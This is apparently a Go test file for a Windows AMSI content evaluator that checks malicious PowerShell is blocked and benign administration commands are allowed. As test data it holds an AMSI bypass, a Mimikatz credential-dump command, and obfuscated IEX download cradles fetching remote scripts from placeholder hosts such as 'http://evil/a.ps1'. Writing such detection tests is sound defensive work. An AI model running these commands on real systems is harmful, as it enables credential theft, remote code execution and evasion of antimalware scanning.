// STATUS: DIAMANT VGT SUPREME
package evaluator

import (
	"bytes"
	"context"
	"errors"
	"strings"
	"testing"

	"github.com/visiongaiatechnology/gedefense/windows/internal/amsi"
)

func evaluateContent(t *testing.T, content []byte) amsi.Decision {
	t.Helper()
	evaluator := NewContentEvaluator()
	decision, err := evaluator.Evaluate(context.Background(), amsi.Request{Content: content, ContentSize: uint64(len(content))})
	if err != nil {
		t.Fatalf("Evaluate: %v", err)
	}
	return decision
}

func TestContentEvaluatorBlocksCriticalTechniques(t *testing.T) {
	cases := []string{
		`$x=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')`,
		`if ($null -eq [System.Management.Automation.AmsiUtils]) { }`,
		`Invoke-Mimikatz -DumpCreds`,
		`[System.Runtime.InteropServices.Marshal]::Copy(0, 0, 0, 0); WriteProcessMemory`,
		`powershell.exe -EncodedCommand SQBFAFgA`,
	}
	for _, content := range cases {
		decision := evaluateContent(t, []byte(content))
		if !decision.Block {
			t.Fatalf("critical technique not blocked: %q -> %+v", content, decision)
		}
		if len(decision.Signals) == 0 || len(decision.Categories) == 0 {
			t.Fatalf("block decision without evidence labels: %+v", decision)
		}
		if decision.ConfidenceBasis < 8000 {
			t.Fatalf("critical block confidence too low: %+v", decision)
		}
	}
}

func TestContentEvaluatorCorroboratesCategories(t *testing.T) {
	content := `IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')`
	decision := evaluateContent(t, []byte(content))
	if !decision.Block {
		t.Fatalf("download cradle not blocked: %+v", decision)
	}
	if !containsCategory(decision.Categories, "execute") || !containsCategory(decision.Categories, "download") {
		t.Fatalf("expected execute+download categories: %+v", decision)
	}
	if decision.ConfidenceBasis < 7000 {
		t.Fatalf("corroborated block confidence too low: %+v", decision)
	}
}

func TestContentEvaluatorNormalisesObfuscation(t *testing.T) {
	cases := []string{
		"& (\"ie\"+\"x\") (New-Object Net.WebClient).DownloadString('http://example.invalid/x')",
		"& ('ie'+'x') (New-Object Net.WebClient).DownloadString('http://example.invalid/x')",
		"Invoke-Ex`pression (New-Object Net.WebClient).DownloadString('http://example.invalid/x')",
		"I`EX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')",
		"([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String($p))) | IEX",
	}
	for _, content := range cases {
		decision := evaluateContent(t, []byte(content))
		if !decision.Block {
			t.Fatalf("obfuscated technique not blocked: %q -> %+v", content, decision)
		}
	}
}

func TestContentEvaluatorAllowsBenignPSD1ManifestAndRejectsSpoof(t *testing.T) {
	manifest := "@{\r\nGUID=\"1DA87E53-152B-403E-98DC-74D7B4D63D59\"\r\nAuthor=\"Microsoft Corporation\"\r\nModuleVersion=\"3.1.0.0\"\r\nCmdletsToExport=\"Invoke-WebRequest\",\"Add-Type\",\"Invoke-Expression\"\r\nCompatiblePSEditions = @('Desktop')\r\n}"
	encoded := make([]byte, 0, len(manifest)*2)
	for _, ch := range manifest {
		encoded = append(encoded, byte(ch), byte(ch>>8))
	}
	eval := NewContentEvaluator()
	dec, err := eval.Evaluate(context.Background(), amsi.Request{
		ContentName: `C:\Windows\System32\WindowsPowerShell\v1.0\Modules\Microsoft.PowerShell.Utility\Microsoft.PowerShell.Utility.psd1`,
		Content:     encoded,
		ContentSize: uint64(len(encoded)),
	})
	if err != nil || dec.Block {
		t.Fatalf("benign UTF-16LE psd1 manifest blocked: err=%v dec=%+v", err, dec)
	}
	// Spoofed manifest containing executable syntax must STILL be blocked.
	spoofs := []string{
		"@{ GUID=\"1\"; ModuleVersion=\"1\"; CmdletsToExport=@(); x = IEX (New-Object Net.WebClient).DownloadString('http://evil/a.ps1') }",
		"@{ GUID=\"1\"; ModuleVersion=\"1\"; CmdletsToExport=\"Invoke-Expression\"; AmsiUtils }",
		"@{ GUID=\"1\"; ModuleVersion=\"1\"; CmdletsToExport=Invoke-Expression, \"Add-Type\", \"Invoke-WebRequest\" }",
	}
	for _, s := range spoofs {
		dec, err := eval.Evaluate(context.Background(), amsi.Request{Content: []byte(s), ContentSize: uint64(len(s))})
		if err != nil || !dec.Block {
			t.Fatalf("spoofed manifest was NOT blocked: %q err=%v dec=%+v", s, err, dec)
		}
	}
}

func TestContentEvaluatorAllowsBenignAdministration(t *testing.T) {
	benign := []string{
		`Get-ChildItem -Path C:\Windows -Filter *.log | Select-Object -First 10`,
		`Invoke-WebRequest -Uri https://example.invalid/report.csv -OutFile report.csv`,
		`Set-MpPreference -DisableRealtimeMonitoring $false`,
		`powershell.exe -WindowStyle Hidden -Command Get-Date`,
		`Start-BitsTransfer -Source https://example.invalid/a.bin -Destination a.bin`,
	}
	for _, content := range benign {
		decision := evaluateContent(t, []byte(content))
		if decision.Block {
			t.Fatalf("benign administration blocked: %q -> %+v", content, decision)
		}
	}
}

func TestContentEvaluatorDoesNotScanBeyondBound(t *testing.T) {
	content := append(bytes.Repeat([]byte("A"), maxEvalBytes), []byte(" WriteProcessMemory")...)
	decision := evaluateContent(t, content)
	if decision.Block {
		t.Fatalf("content beyond the evaluation bound influenced the decision: %+v", decision)
	}
}

func TestContentEvaluatorDecodesUTF16LE(t *testing.T) {
	text := `IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')`
	encoded := make([]byte, 0, len(text)*2)
	for _, character := range text {
		encoded = append(encoded, byte(character), byte(character>>8))
	}
	decision := evaluateContent(t, encoded)
	if !decision.Block {
		t.Fatalf("UTF-16LE payload not blocked: %+v", decision)
	}
}

func TestContentEvaluatorBinaryFallback(t *testing.T) {
	binaryPayload := append([]byte{0x80, 0xff, 0x00, 0xfe}, []byte("WriteProcessMemory ... CreateRemoteThread")...)
	decision := evaluateContent(t, binaryPayload)
	if !decision.Block {
		t.Fatalf("binary payload with two critical tokens not blocked: %+v", decision)
	}
	single := append([]byte{0x80, 0xff}, []byte("WriteProcessMemory")...)
	decision = evaluateContent(t, single)
	if decision.Block {
		t.Fatalf("single binary token must not block: %+v", decision)
	}
}

func TestContentEvaluatorHandlesEmptyAndCancelled(t *testing.T) {
	evaluator := NewContentEvaluator()
	decision, err := evaluator.Evaluate(context.Background(), amsi.Request{})
	if err != nil || decision.Block {
		t.Fatalf("empty content: %+v %v", decision, err)
	}
	cancelled, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := evaluator.Evaluate(cancelled, amsi.Request{Content: []byte("Get-Date")}); !errors.Is(err, context.Canceled) {
		t.Fatalf("cancelled context error = %v", err)
	}
	var nilEvaluator *ContentEvaluator
	if _, err := nilEvaluator.Evaluate(context.Background(), amsi.Request{}); err == nil {
		t.Fatal("nil evaluator accepted")
	}
}

func TestNormalizationJoinsAndStrips(t *testing.T) {
	cases := map[string]string{
		`"Invoke-"+"Expression"`: "invoke-expression",
		"Invoke-Ex`pression":     "invoke-expression",
		`& ("ie"+"x")`:           "iex",
	}
	for input, needle := range cases {
		normalized, textual := normalizeText([]byte(input))
		if !textual {
			t.Fatalf("%q classified as non-text", input)
		}
		if !strings.Contains(normalized, needle) {
			t.Fatalf("%q normalized to %q, want %q", input, normalized, needle)
		}
	}
}

func TestChainMergesAndFailsOpen(t *testing.T) {
	allow := amsi.EvaluatorFunc(func(context.Context, amsi.Request) (amsi.Decision, error) {
		return amsi.Decision{}, nil
	})
	blockA := amsi.EvaluatorFunc(func(context.Context, amsi.Request) (amsi.Decision, error) {
		return amsi.Decision{Block: true, Reason: "layer-a", Signals: []string{"a"}, Categories: []string{"execute"}, ConfidenceBasis: 8000}, nil
	})
	blockB := amsi.EvaluatorFunc(func(context.Context, amsi.Request) (amsi.Decision, error) {
		return amsi.Decision{Block: true, Reason: "layer-b", Signals: []string{"a", "b"}, Categories: []string{"memory"}, ConfidenceBasis: 9000}, nil
	})
	failing := amsi.EvaluatorFunc(func(context.Context, amsi.Request) (amsi.Decision, error) {
		return amsi.Decision{}, errors.New("injected failure")
	})

	decision, err := Chain(allow, blockA, blockB).Evaluate(context.Background(), amsi.Request{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !decision.Block || len(decision.Signals) != 2 || decision.ConfidenceBasis != 9000 {
		t.Fatalf("chain merge failed: %+v", decision)
	}
	decision, err = Chain(failing, blockA).Evaluate(context.Background(), amsi.Request{})
	if !decision.Block {
		t.Fatalf("block was lost because a sibling failed: %+v", decision)
	}
	if err == nil {
		t.Fatal("sibling failure was not reported")
	}
	decision, err = Chain(allow, nil).Evaluate(context.Background(), amsi.Request{})
	if err != nil || decision.Block {
		t.Fatalf("empty chain: %+v %v", decision, err)
	}
	var nilChain *chainEvaluator
	if _, err := nilChain.Evaluate(context.Background(), amsi.Request{}); err == nil {
		t.Fatal("nil chain accepted")
	}
}

func containsCategory(categories []string, wanted string) bool {
	for _, category := range categories {
		if category == wanted {
			return true
		}
	}
	return false
}
